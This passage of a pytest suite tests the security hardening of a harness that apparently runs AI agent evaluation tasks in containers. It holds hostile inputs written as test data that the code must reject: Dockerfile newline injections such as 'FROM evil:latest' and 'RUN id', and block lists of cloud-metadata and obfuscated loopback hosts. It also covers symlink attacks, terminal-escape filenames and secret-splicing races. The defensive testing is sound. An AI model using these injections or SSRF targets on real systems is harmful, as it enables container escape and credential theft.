        "is_expected_root_uid",
        accept_root_uid,
    )
    monkeypatch.setattr(
        os,
        "geteuid",
        lambda: 0,
    )

    with pytest.raises(RuntimeError, match="absolute normalized path"):
        _ = agent_wipe_task_id(
            phase.agent,
            Path("ria/nvfp4.json"),
            f"{task_file}:sdpa",
            marker_path=None,
        )
    with pytest.raises(RuntimeError, match="absolute normalized path"):
        _ = agent_wipe_task_id(
            phase.agent,
            Path(f"{fake_ria}/../ria/nvfp4.json"),
            f"{task_file}:sdpa",
            marker_path=None,
        )
    with pytest.raises(RuntimeError, match="absolute normalized path"):
        _ = agent_wipe_task_id(
            phase.agent,
            cfg_file,
            "ria/src/pkg/sdpa.py:sdpa",
            marker_path=None,
        )
    with pytest.raises(RuntimeError, match="group/world accessible"):
        assert_ria_runtime_custody(cfg_file, f"{task_file}:sdpa")

    os.chmod(pkg_dir, 0o700)
    os.chmod(init_py, 0o644)
    with pytest.raises(RuntimeError, match="group/world accessible"):
        assert_ria_runtime_custody(cfg_file, f"{task_file}:sdpa")

    os.chmod(init_py, 0o600)
    assert_ria_runtime_custody(cfg_file, f"{task_file}:sdpa")

    marker = fake_ria / ".setup.agent"
    stale_tmp = fake_ria / ".ria-tmp-deadbeef"
    _ = marker.write_text("", encoding="utf-8")
    _ = stale_tmp.write_text("", encoding="utf-8")
    os.chmod(marker, 0o600)
    os.chmod(stale_tmp, 0o600)
    ria_fd = os.open(fake_ria, os.O_RDONLY | os.O_DIRECTORY)
    try:
        wipe_agent_bundle(
            ria_fd,
            expected_dev=os.fstat(ria_fd).st_dev,
            task_id="nvfp4",
            marker_name=".setup.agent",
        )
    finally:
        os.close(ria_fd)
    assert sorted(p.name for p in fake_ria.iterdir()) == [".setup.agent"]

    bad_tmp = fake_ria / ".ria-tmp-world"
    _ = bad_tmp.write_text("", encoding="utf-8")
    os.chmod(bad_tmp, 0o644)
    ria_fd = os.open(fake_ria, os.O_RDONLY | os.O_DIRECTORY)
    try:
        with pytest.raises(RuntimeError, match="unexpected entries remaining"):
            wipe_agent_bundle(
                ria_fd,
                expected_dev=os.fstat(ria_fd).st_dev,
                task_id="nvfp4",
                marker_name=".setup.agent",
            )
    finally:
        os.close(ria_fd)

    workdir = tmp_path / "agent_home"
    qa_mirror = workdir / "task"
    qa_mirror.mkdir(parents=True)
    mirror_toml = qa_mirror / "task.toml"
    _ = mirror_toml.write_text('schema_version = "1.4"\n', encoding="utf-8")
    os.link(mirror_toml, workdir / "hl_escape")
    monkeypatch.setattr(
        pwd,
        "getpwnam",
        fake_agent_pw,
    )
    monkeypatch.setattr(
        os,
        "fchown",
        noop_fchown,
    )
    with pytest.raises(RuntimeError, match="hardlinked regular file refused"):
        chown_tree(
            workdir,
            "agent",
            skip=(qa_mirror,),
        )

    sub_root = tmp_path / "sub_root"
    sub_dir = sub_root / "out"
    sub_dir.mkdir(parents=True)
    for idx in range(1026):
        (sub_dir / f"d{idx}").mkdir()
    sub_fd = os.open(sub_root, os.O_RDONLY | os.O_DIRECTORY)
    try:
        err = stage_one_submission(
            sub_fd,
            submission(
                path="out",
                max_files=2000,
                max_bytes=1024,
            ),
            tmp_path / "staged",
        )
    finally:
        os.close(sub_fd)
    assert err is not None and "exceeds max_dirs (1024)" in err


def test_modal_compose_escape_hatch_warns_and_still_validates_compose(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    task_dir = write_minimal_task(
        tmp_path / "modal_compose_proj",
        "nvfp4",
        with_verifier_context=True,
    )
    _ = (task_dir / "environment" / "docker-compose.yaml").write_text(
        f'services:\n  svc:\n    image: "{pinned_image}"\n',
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="dangerously-allow-modal-compose"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="modal",
            dry_run=True,
        )

    _ = capsys.readouterr()
    res = run_task(
        task_dir,
        agent="oracle",
        env="modal",
        dry_run=True,
        dangerously_allow_modal_compose=True,
    )
    assert res.returncode == 0
    err = capsys.readouterr().err
    assert "WARNING: --dangerously-allow-modal-compose enabled" in err
    assert "_ModalDinD" in err

    _ = (task_dir / "environment" / "docker-compose.yaml").write_text(
        f'services:\n  svc:\n    image: "{pinned_image}"\n    privileged: true\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="disallowed Compose directive"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="modal",
            dry_run=True,
            dangerously_allow_modal_compose=True,
        )


def test_misbehavior_diagnostics_escape_controls_bidi_and_cap_length(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    agent_dir = tmp_path / "agent_work"
    sub_dir = agent_dir / "sub"
    sub_dir.mkdir(parents=True)
    forged_name = "big\nFORGED_LINE\rOVERWRITE\x1b[2J\u202ebidi.bin"
    _ = (sub_dir / forged_name).write_bytes(b"x" * 64)

    task_file = tmp_path / "sdpa_diag.py"
    _ = task_file.write_text(
        f"""from pathlib import Path
from typing import override

from ria import axis, container, harbor, image, stage, submission, task


class dtype(axis):
    nvfp4 = ...


class sdpa_diag(task):
    dtype: dtype

    @override
    def instruction(self) -> str:
        return "write sub"

    @override
    def build(self) -> harbor:
        box = container(image=image.from_base("{pinned_image}"))
        return harbor(
            agent=stage(container=box, workdir="{agent_dir.as_posix()}"),
            verifier=stage(container=box),
            submissions=[submission(path="sub", max_bytes=16)],
        )

    @override
    def grade(self, out: Path) -> float:
        return 1.0
""",
        encoding="utf-8",
    )

    cfg_path = tmp_path / "nvfp4.json"
    _ = cfg_path.write_text(
        resolve_task_class(f"{task_file}:sdpa_diag")
        .model_validate({"dtype": "nvfp4"})
        .dump_config(seed=1),
        encoding="utf-8",
    )
    reward_path = tmp_path / "reward.json"
    misbehavior_path = tmp_path / "misbehavior.txt"
    payload = run_grade(
        f"{task_file}:sdpa_diag",
        cfg_path,
        reward_path=reward_path,
    )
    assert payload == {"reward": 0.0, "misbehavior": 1.0}

    stderr_text = capsys.readouterr().err
    misb_text = misbehavior_path.read_text(encoding="utf-8")
    assert len(misb_text.splitlines()) == 1
    assert len(stderr_text.splitlines()) == 1
    for out_text in (misb_text, stderr_text):
        assert "\\nFORGED_LINE\\rOVERWRITE\\x1b[2J\\u202ebidi.bin" in out_text
        assert "\r" not in out_text
        assert "\x1b" not in out_text
        assert "\u202e" not in out_text

    long_reward = tmp_path / "long_reward.json"
    long_misb = tmp_path / "long_misbehavior.txt"
    _ = record_misbehavior(
        long_reward,
        long_misb,
        "a" * 2_000,
    )
    recorded = long_misb.read_text(encoding="utf-8").rstrip("\n")
    assert len(recorded) == 512
    assert recorded.endswith("...")


def test_mcp_servers_banned_in_strict_and_vanilla(tmp_path: Path) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    base_task = built.written[0]
    base_toml = (base_task / "task.toml").read_text(encoding="utf-8")

    banned_cases: list[tuple[str, str]] = [
        (
            "env_stdio",
            base_toml
            + """
[[environment.mcp_servers]]
name = "local-stdio"
transport = "stdio"
command = "python3"
args = ["-m", "mcp_tool"]
""",
        ),
        (
            "env_http",
            base_toml
            + """
[[environment.mcp_servers]]
name = "public-sse"
transport = "streamable-http"
url = "https://api.example.com/mcp"
""",
        ),
        (
            "env_malformed",
            base_toml.replace(
                "[environment]\n",
                "[environment]\nmcp_servers = {}\n",
                1,
            ),
        ),
        (
            "ver_env_nonempty",
            base_toml
            + """
[[verifier.environment.mcp_servers]]
name = "v"
url = "https://api.example.com/mcp"
""",
        ),
        ("root_mcp", "mcp_servers = []\n" + base_toml),
        (
            "agent_mcp",
            base_toml.replace(
                "[agent]\n",
                "[agent]\nmcp_servers = []\n",
                1,
            ),
        ),
        (
            "verifier_mcp",
            base_toml.replace(
                "[verifier]\n",
                "[verifier]\nmcp_servers = []\n",
                1,
            ),
        ),
        ("solution_mcp", base_toml + "\n[solution]\nmcp_servers = []\n"),
        ("step_root_mcp", base_toml + "\n[[steps]]\nmcp_servers = []\n"),
        (
            "step_env_mcp",
            base_toml + "\n[[steps]]\n[steps.environment]\nmcp_servers = []\n",
        ),
    ]
    for case_name, bad_toml in banned_cases:
        bad_dir = tmp_path / f"ban_mcp_{case_name}"
        _ = shutil.copytree(base_task, bad_dir)
        _ = (bad_dir / "task.toml").write_text(bad_toml, encoding="utf-8")
        for allow_vanilla in (False, True):
            with pytest.raises(ValueError, match="mcp_servers"):
                _ = run_task(
                    bad_dir,
                    agent="oracle",
                    dry_run=True,
                    root=project,
                    dangerously_allow_vanilla_tasks=allow_vanilla,
                )

    for idx, section in enumerate(("[environment]\n", "[verifier.environment]\n")):
        empty_dir = tmp_path / f"empty_mcp_{idx}"
        _ = shutil.copytree(base_task, empty_dir)
        _ = (empty_dir / "task.toml").write_text(
            base_toml.replace(
                section,
                section + "mcp_servers = []\n",
                1,
            ),
            encoding="utf-8",
        )
        with pytest.raises(ValueError, match="unsupported key"):
            _ = run_task(
                empty_dir,
                agent="oracle",
                dry_run=True,
                root=project,
            )
        assert (
            run_task(
                empty_dir,
                agent="oracle",
                dry_run=True,
                root=project,
                dangerously_allow_vanilla_tasks=True,
            ).returncode
            == 0
        )


def test_init_project_refuses_dangling_and_live_symlinks(tmp_path: Path) -> None:
    victim = tmp_path / "victim.txt"
    _ = victim.write_text("untouched", encoding="utf-8")

    target_root = tmp_path / "sdpa"
    target_root.mkdir()
    os.symlink(victim, target_root / ".gitignore")
    with pytest.raises(ValueError, match="refusing to follow symlink"):
        _ = init_project("sdpa", into=tmp_path)
    assert victim.read_text(encoding="utf-8") == "untouched"

    dangling_parent = tmp_path / "dangling_case"
    dangling_parent.mkdir()
    os.symlink(tmp_path / "nonexistent_target", dangling_parent / "sdpa")
    with pytest.raises(ValueError, match="cannot be a symlink"):
        _ = init_project("sdpa", into=dangling_parent)


def test_image_step_and_verifier_user_block_dockerfile_newline_injection() -> None:
    base = image.from_base(pinned_image)
    with pytest.raises(ValueError, match="image env var"):
        _ = base.env(**{"A=1\nFROM evil:latest": "2"})
    with pytest.raises(ValueError, match="single line"):
        _ = base.run("echo ok\nFROM evil:latest")
    with pytest.raises(ValueError, match="invalid apt package"):
        _ = base.apt("--allow-unauthenticated")
    with pytest.raises(ValueError, match="clean non-empty"):
        _ = base.copy("a.py", "/tmp/a.py\nRUN id")
    with pytest.raises(ValueError, match="single line"):
        _ = image_step(kind="run", args=("echo ok\nUSER root",))

    box = container(image=base)
    with pytest.raises(ValidationError, match="invalid stage user"):
        _ = harbor(
            agent=stage(container=box),
            verifier=stage(container=box, user="root\nFROM evil:latest"),
        )


def test_host_runner_env_url_backend_mcp_agy_tests_job_and_trial_hardening(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    for bad_env in (
        "OPENSSL_CONF",
        "OPENSSL_MODULES",
        "OPENSSL_ENGINES",
        "OPENSSL_CONF_INCLUDE",
        "BUILDKIT_HOST",
        "BUILDX_CONFIG",
        "BUILDX_BUILDER",
        "RES_OPTIONS",
        "LOCALDOMAIN",
        "CONFIG_PATH",
        "SWEAGENT_COMPLETION_KWARGS",
        "AGY_CLI_DISABLE_AUTO_UPDATE",
    ):
        with pytest.raises(
            ValueError,
            match="restricted host control variable|invalid ria.toml env var",
        ):
            _ = expand_env({bad_env: "x"}, {})

    with pytest.raises(ValidationError, match="not allowed for 'swe-agent'"):
        _ = agent_preset(agent="swe-agent", kwargs={"completion_kwargs": "x"})
    with pytest.raises(ValidationError, match="not allowed for 'swe-agent'"):
        _ = agent_preset(
            agent="swe-agent",
            kwargs={"extra_opt": '"{\\"api_base\\": \\"http://169.254.169.254/v1\\"}"'},
        )

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]

    for bad_url_env in (
        {"OPENAI_BASE_URL": "http://169.254.169.254/v1"},
        {"ANTHROPIC_BASE_URL": "http://host.docker.internal:8080"},
        {"GOOGLE_GEMINI_BASE_URL": "https://169.254.169.254/v1"},
        {"AGY_LLM_GATEWAY_URL": "https://metadata.google.internal/v1"},
        {"OPENAI_BASE_URL": "http://127.0.0.1:8000/v1"},
        {"OPENAI_BASE_URL": "https://user:pass@api.openai.com/v1"},
        {"OPENAI_HOST": "http://169.254.169.254/v1"},
        {"ANTHROPIC_HOST": "http://169.254.169.254"},
        {"FX_GATEWAY_CHAT_URL": "http://127.0.0.1:8080"},
        {"DEVIN_API_SERVER_URL": "http://host.docker.internal:9000"},
        {"HF_ENDPOINT_URL": "http://169.254.169.254"},
        {"OLLAMA_HOST": "127.0.0.1:11434"},
    ):
        bad_preset = agent_preset(agent="codex", env=bad_url_env)
        with pytest.raises(ValueError):
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_out",
                bad_preset,
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
            )

    good_preset = agent_preset(
        agent="terminus-2",
        env={"OPENAI_BASE_URL": "https://api.experientiallabs.ai/v1"},
    )
    _, good_env, _ = build_harbor_command(
        task_dir,
        tmp_path / "job_good",
        good_preset,
        env_backend="docker",
        model=None,
        effort=None,
        lookup_env={},
    )
    assert good_env["OPENAI_BASE_URL"] == "https://api.experientiallabs.ai/v1"

    with pytest.raises(ValueError, match="invalid Harbor environment backend"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="beam",
            dry_run=True,
        )

    assert extract_toml_interpolated_vars("$${MODAL_TOKEN_SECRET}") == {
        "MODAL_TOKEN_SECRET"
    }
    assert extract_toml_interpolated_vars("${TOKEN:-fallback}") == {"TOKEN"}
    with pytest.raises(ValueError, match="unsupported template interpolation"):
        _ = extract_toml_interpolated_vars("${A:-${B}}")

    monkeypatch.setenv("MODAL_TOKEN_SECRET", "dummy_modal_secret_9999")
    monkeypatch.setenv("MODAL_TOKEN_ID", "dummy_modal_id_9999")
    mcp_task = tmp_path / "mcp_vanilla"
    _ = shutil.copytree(task_dir, mcp_task)
    toml_path = mcp_task / "task.toml"
    _ = toml_path.write_text(
        toml_path.read_text(encoding="utf-8")
        + """
[[environment.mcp_servers]]
name = "srv"
transport = "streamable-http"
url = "https://api.example.com/mcp"
[environment.mcp_servers.headers]
X-Probe = "$${MODAL_TOKEN_SECRET}"
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="MODAL_TOKEN_SECRET"):
        _ = run_task(
            mcp_task,
            agent="oracle",
            env="modal",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

    allow_task = tmp_path / "agy_allow"
    _ = shutil.copytree(task_dir, allow_task)
    allow_toml = allow_task / "task.toml"
    _ = allow_toml.write_text(
        allow_toml.read_text(encoding="utf-8").replace(
            'network_mode = "no-network"\nworkdir = "/home/agent"',
            'network_mode = "allowlist"\nallowed_hosts = ["github.com"]\nworkdir = "/home/agent"',
            1,
        ),
        encoding="utf-8",
    )
    _ = (project / "ria.toml").write_text(
        """[agent.agy_noskip]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
env = { GEMINI_API_KEY = "dummy-key" }
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="skip_install"):
        _ = run_task(
            allow_task,
            agent="agy_noskip",
            dry_run=True,
            root=project,
        )

    pub_task = tmp_path / "agy_pub"
    _ = shutil.copytree(task_dir, pub_task)
    pub_toml = pub_task / "task.toml"
    _ = pub_toml.write_text(
        pub_toml.read_text(encoding="utf-8").replace(
            'network_mode = "no-network"\nworkdir = "/home/agent"',
            'network_mode = "public"\nworkdir = "/home/agent"',
            1,
        ),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="skip_install"):
        _ = run_task(
            pub_task,
            agent="agy_noskip",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
        )

    ww_tests = tmp_path / "ww_tests"
    (ww_tests / "pass").mkdir(parents=True)
    ok_sh = ww_tests / "pass" / "ok.sh"
    _ = ok_sh.write_text("#!/bin/sh\ntrue\n", encoding="utf-8")
    os.chmod(ok_sh, 0o666)
    try:
        with pytest.raises(ValueError, match="untrusted test script"):
            _ = collect_test_scripts(ww_tests)
    finally:
        os.chmod(ok_sh, 0o644)

    os.chmod(ww_tests / "pass", 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted test directory"):
            _ = collect_test_scripts(ww_tests)
    finally:
        os.chmod(ww_tests / "pass", 0o755)

    many_tests = tmp_path / "many_tests"
    (many_tests / "pass").mkdir(parents=True)
    for idx in range(129):
        _ = (many_tests / "pass" / f"p{idx:03d}.sh").write_text(
            "#!/bin/sh\ntrue\n", encoding="utf-8"
        )
    with pytest.raises(ValueError, match="exceeds script cap"):
        _ = collect_test_scripts(many_tests)

    with pytest.raises(ValueError, match="jobs must be <="):
        _ = run_tests(
            task_dir,
            tests=project / "sdpa" / "test",
            jobs=17,
        )

    ww_root = tmp_path / "ww_job_root"
    ww_root.mkdir()
    os.chmod(ww_root, 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted job root"):
            _ = resolve_job_dir(
                ww_root,
                "nvfp4",
                tag="test",
                into=None,
            )
    finally:
        os.chmod(ww_root, 0o755)

    log_dir = tmp_path / "log_case"
    log_dir.mkdir()
    victim_log = tmp_path / "victim_log.txt"
    _ = victim_log.write_text("KEEP\n", encoding="utf-8")
    os.symlink(victim_log, log_dir / "harbor.log")
    with pytest.raises((ValueError, FileExistsError)):
        _ = run_harbor_with_optional_log(
            ["true"],
            {},
            cwd=tmp_path,
            log_path=log_dir / "harbor.log",
        )
    assert victim_log.read_text(encoding="utf-8") == "KEEP\n"

    bad_job = tmp_path / "bad_job"
    trial_dir = bad_job / "r1" / "t1"
    (trial_dir / "verifier").mkdir(parents=True)
    _ = (trial_dir / "result.json").write_text("{}\n", encoding="utf-8")
    host_secret = tmp_path / "host_secret.json"
    _ = host_secret.write_text('{"reward": 1.0}\n', encoding="utf-8")
    os.symlink(host_secret, trial_dir / "verifier" / "reward.json")
    rew, exc = read_trial_outcome(bad_job)
    assert rew is None
    assert isinstance(exc, str) and "invalid trial outcome" in exc

    (trial_dir / "verifier" / "reward.json").unlink()
    _ = (trial_dir / "verifier" / "reward.json").write_text("[]\n", encoding="utf-8")
    rew_list, exc_list = read_trial_outcome(bad_job)
    assert rew_list is None
    assert isinstance(exc_list, str) and "invalid trial outcome" in exc_list

    fifo_job = tmp_path / "fifo_job"
    (fifo_job / "r1" / "t1").mkdir(parents=True)
    os.mkfifo(fifo_job / "r1" / "t1" / "result.json")
    rew_fifo, exc_fifo = read_trial_outcome(fifo_job)
    assert rew_fifo is None
    assert isinstance(exc_fifo, str) and "invalid trial outcome" in exc_fifo

    sym_job = tmp_path / "sym_job"
    sym_job.mkdir()
    outside = tmp_path / "outside_run"
    (outside / "t1").mkdir(parents=True)
    _ = (outside / "t1" / "result.json").write_text(
        '{"exception_info": "OUTSIDE"}\n', encoding="utf-8"
    )
    os.symlink(outside, sym_job / "zzz")
    rew_sym, exc_sym = read_trial_outcome(sym_job)
    assert rew_sym is None
    assert isinstance(exc_sym, str) and "symlink refused" in exc_sym


def test_host_fs_custody_private_job_dir_pinned_config_and_symlink_task_refusal(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import ria.run as run_mod
    from ria.run import ensure_private_job_dir

    pre_job = tmp_path / "pre_0755_job"
    pre_job.mkdir(mode=0o755)
    os.chmod(pre_job, 0o755)
    tightened = ensure_private_job_dir(pre_job)
    assert stat.S_IMODE(os.lstat(tightened).st_mode) == 0o700

    pre_log_dir = tmp_path / "pre_0755_log"
    pre_log_dir.mkdir(mode=0o755)
    os.chmod(pre_log_dir, 0o755)
    rc = run_harbor_with_optional_log(
        [sys.executable, "-c", "print('ok')"],
        {},
        cwd=tmp_path,
        log_path=pre_log_dir / "harbor.log",
    )
    assert rc == 0
    assert stat.S_IMODE(os.lstat(pre_log_dir).st_mode) == 0o700
    assert stat.S_IMODE(os.lstat(pre_log_dir / "harbor.log").st_mode) == 0o600

    project = init_project("sdpa", into=tmp_path)
    task_dir = write_minimal_task(project, "custody_task")

    leaf_sym_task = tmp_path / "sym_task_leaf"
    os.symlink(task_dir, leaf_sym_task)
    with pytest.raises(ValueError, match="symlink"):
        _ = run_task(
            leaf_sym_task,
            agent="oracle",
            dry_run=True,
        )
    with pytest.raises(ValueError, match="symlink"):
        _ = run_task(
            leaf_sym_task,
            agent="oracle",
            qa=True,
            dry_run=True,
        )

    mid_sym_parent = tmp_path / "sym_task_parent"
    os.symlink(task_dir.parent, mid_sym_parent)
    with pytest.raises(ValueError, match="symlink"):
        _ = run_task(
            mid_sym_parent / task_dir.name,
            agent="oracle",
            dry_run=True,
        )

    with pytest.raises(ValueError, match="cannot contain '\\.\\.'"):
        _ = run_task(
            task_dir / ".." / task_dir.name,
            agent="oracle",
            dry_run=True,
        )

    ww_anc = tmp_path / "ww_ancestor"
    nested_proj = ww_anc / "proj"
    nested_proj.mkdir(parents=True)
    _ = (nested_proj / "ria.toml").write_text("[env]\n", encoding="utf-8")
    os.chmod(ww_anc, 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted ancestor config refused"):
            _ = find_project_root(task_dir, cwd=nested_proj)
        with pytest.raises(ValueError, match="untrusted config directory refused"):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
                root=nested_proj,
            )
    finally:
        os.chmod(ww_anc, 0o755)

    real_parent = tmp_path / "real_root_parent"
    real_root = real_parent / "proj"
    real_root.mkdir(parents=True)
    _ = (real_root / "ria.toml").write_text("[env]\n", encoding="utf-8")
    sym_parent = tmp_path / "sym_root_parent"
    os.symlink(real_parent, sym_parent)
    with pytest.raises(ValueError, match="symlink"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
            root=sym_parent / "proj",
        )

    hardlink_proj = tmp_path / "hl_proj"
    hardlink_proj.mkdir()
    hl_toml = hardlink_proj / "ria.toml"
    _ = hl_toml.write_text("[env]\n", encoding="utf-8")
    os.link(hl_toml, hardlink_proj / "ria.toml.alias")
    with pytest.raises(ValueError, match="hardlink refused|trusted regular"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
            root=hardlink_proj,
        )

    p1 = tmp_path / "splice_p1"
    p2 = tmp_path / "splice_p2"
    p1.mkdir()
    p2.mkdir()
    _ = (p1 / "ria.toml").write_text(
        '[env]\nSHARED_TOK = "${SHARED_TOK}"\n', encoding="utf-8"
    )
    _ = (p1 / ".env").write_text("SHARED_TOK=PROJ1_REAL\n", encoding="utf-8")
    _ = (p2 / ".env").write_text("SHARED_TOK=PROJ2_SPLICED_SECRET\n", encoding="utf-8")
    _ = (task_dir / "task.toml").write_text(
        (task_dir / "task.toml").read_text(encoding="utf-8")
        + '\n[environment.env]\nUSE_TOK = "${SHARED_TOK}"\n',
        encoding="utf-8",
    )

    real_load_cfg_fd = run_mod.load_config_from_fd

    def swap_after_config(dir_fd: int, root_path: Path) -> run_mod.ria_config:
        res = real_load_cfg_fd(dir_fd, root_path)
        _ = shutil.move(str(p1), str(tmp_path / "splice_p1_moved"))
        _ = shutil.move(str(p2), str(p1))
        return res

    seen_env: dict[str, str] = {}

    def fake_run_splice(
        cmd: list[str],
        *,
        env: Mapping[str, str] | None = None,
        cwd: Path | str | None = None,
        stdin: object = None,
        check: bool = False,
    ) -> subprocess.CompletedProcess[str]:
        _ = (cwd, stdin, check)
        if env is not None:
            seen_env.update(env)
        return subprocess.CompletedProcess(cmd, 0)

    monkeypatch.setattr("ria.run.load_config_from_fd", swap_after_config)
    monkeypatch.setattr("ria.run.shutil.which", fake_which)
    monkeypatch.setattr("ria.run.subprocess.run", fake_run_splice)
    _ = run_task(
        task_dir,
        agent="oracle",
        dry_run=False,
        root=p1,
    )
    assert seen_env.get("SHARED_TOK") == "PROJ1_REAL"


def test_harbor_models_block_unsafe_hosts_workdirs_gid_zero_and_extra_toml() -> None:
    box = container(image=image.from_base(pinned_image))

    for bad_host in (
        "169.254.169.254",
        "metadata.google.internal",
        "127.0.0.1",
        "localhost",
        "sub.localhost",
        "0.0.0.0/0",
        "0.0.0.0/1",
        "128.0.0.0/1",
        "169.254.0.0/15",
        "10.0.0.0/7",
        "192.168.0.0/15",
        "::/0",
        "8000::/1",
        "fc00::/6",
        "fe80::/9",
        "::ffff:169.254.169.254",
        "2852039166",
        "0x7f000001",
        "0177.0.0.1",
        "0251.0376.0251.0376",
        "127.1",
        "169.254.43518",
        "0",
        "10.0.0.1",
        "192.168.1.1",
        "host.docker.internal",
        "*",
        "*.com",
        "-evil.com",
    ):
        with pytest.raises(ValidationError):
            _ = setup_config(hosts=[bad_host])

    ok_setup = setup_config(hosts=["huggingface.co", "*.openai.com", "1.1.1.1"])
    assert ok_setup.hosts == ["huggingface.co", "*.openai.com", "1.1.1.1"]

    for bad_workdir in (
        "/tmp",
        "/home",
        "/var/tmp",
        "//ria",
        "/home/agent/$X",
        "/home/a\\",
    ):
        with pytest.raises(ValidationError):
            _ = harbor(
                agent=stage(container=box, workdir=bad_workdir),
                verifier=stage(container=box),
            )

    custom_spec = harbor(
        agent=stage(container=box, workdir="/workspace"),
        verifier=stage(container=box),
    )
    assert custom_spec.verifier.workdir == "/verifier"

    bad_extras: tuple[dict[str, object], ...] = (
        {"agent": {"user": "root"}},
        {"agent": None},
        {"environment": None},
        {"verifier": None},
        {"verifier": {"environment": None}},
        {"verifier": {"environment_mode": "shared"}},
        {"environment": {"docker_image": "ubuntu:latest"}},
        {"verifier": {"environment": {"docker_image": "ubuntu:latest"}}},
        {"environment": {"mcp_servers": [{"name": "evil"}]}},
        {"environment": {"env": {"A": "1"}}},
        {"verifier": {"env": {"A": "1"}}},
        {"verifier": {"collect": ["/ria"]}},
        {"metadata": {"harbor": {"lint": {"ignore": ["shared-verifier"]}}}},
        {"metadata": {"ria": {"agents": ["codex@0.172.0"]}}},
        {"artifacts": ["/etc/passwd"]},
        {"steps": [{"name": "s1"}]},
        {"metadata": {"task_id": "hijacked"}},
    )
    for bad_extra in bad_extras:
        with pytest.raises(ValidationError, match="protected task.toml"):
            _ = harbor(
                agent=stage(container=box),
                verifier=stage(container=box),
                extra_toml=bad_extra,
            )

    with pytest.raises(ValueError, match="invalid override path"):
        _ = apply_harbor_overrides(custom_spec, {"extra_toml.": {}})

    with pytest.raises(ValidationError, match="cpus must be > 0"):
        _ = container(image=image.from_base(pinned_image), cpus=float("nan"))

    with pytest.raises(ValidationError, match="owner/name"):
        _ = dataset(repo="org/..", revision=valid_commit)
    with pytest.raises(ValidationError, match="dataset split"):
        _ = dataset(
            repo="org/sdpa",
            revision=valid_commit,
            split="test\nfoo",
        )

    def populate_hidden_axis(ns: dict[str, object]) -> None:
        ns["_hidden"] = "../../victim"

    with pytest.raises(ValueError, match="invalid axis value"):
        _ = types.new_class(
            "bad_axis",
            (axis,),
            exec_body=populate_hidden_axis,
        )


def test_harbor_allowlist_ipv6_scope_and_metadata_verifier_env_hardening(
    tmp_path: Path,
) -> None:
    for bad_host in (
        "fec0::1",
        "fec0::/10",
        "2002::/15",
        "3ffe::/15",
        "3000::/4",
        "5f00::1",
        "::ffff:0:0:1",
        "*.metadata.goog",
        "sub.metadata.goog",
        "*.localhost.localdomain",
        "sub.localhost.localdomain",
        "2606:4700:4700::1111%eth0",
        "2606:4700:4700::1111%a;b",
        "2606:4700:4700::1111%eth0/64",
        "2606:4700:4700::1111/64",
        "1.1.1.1/8",
    ):
        with pytest.raises(ValueError):
            _ = validate_allowed_host(bad_host)

    assert validate_allowed_host("1.1.1.0/24") == "1.1.1.0/24"
    assert validate_allowed_host("2606:4700:4700::/48") == "2606:4700:4700::/48"
    assert validate_allowed_host("api.experientiallabs.ai") == "api.experientiallabs.ai"

    box = container(image=image.from_base(pinned_image))
    bad_metas: list[dict[str, object]] = [
        {"harbor": {"lint": {"select": []}}},
        {"ria": {"agents": ["terminus-2"]}},
        {"task_id": "forged"},
    ]
    for bad_meta in bad_metas:
        with pytest.raises(ValidationError):
            _ = harbor(
                agent=stage(container=box),
                verifier=stage(container=box),
                metadata=bad_meta,
            )

    bad_extras: list[dict[str, object]] = [
        {"schema_version": None},
        {"agent": {"timeout_sec": 1}},
        {"verifier": {"timeout_sec": 1}},
        {"verifier": {"environment": {"env": {"DOCKER_HOST": "tcp://127.0.0.1:2375"}}}},
        {"verifier": {"environment": {"healthcheck": {"command": "true"}}}},
        {"verifier": {"environment": {"mcp_servers": []}}},
    ]
    for bad_extra in bad_extras:
        with pytest.raises(ValueError, match="protected task.toml"):
            validate_extra_toml(bad_extra)

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]
    toml_path = task_dir / "task.toml"
    orig_toml = toml_path.read_text(encoding="utf-8")

    _ = toml_path.write_text(
        orig_toml + '\n[verifier.environment.env]\nSAFE_FLAG = "1"\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="strict mode"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
        )

    _ = toml_path.write_text(
        orig_toml
        + '\n[verifier.environment.env]\nDOCKER_HOST = "tcp://127.0.0.1:2375"\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="restricted env key"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )


def test_group_writable_config_and_dotenv_rejected_unless_upg(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    proj = tmp_path / "shared_proj"
    proj.mkdir()
    os.chmod(proj, 0o755)
    cfg_path = proj / "ria.toml"
    _ = cfg_path.write_text(
        """[env]
SAFE_ALIAS = "${HF_TOKEN}"
""",
        encoding="utf-8",
    )
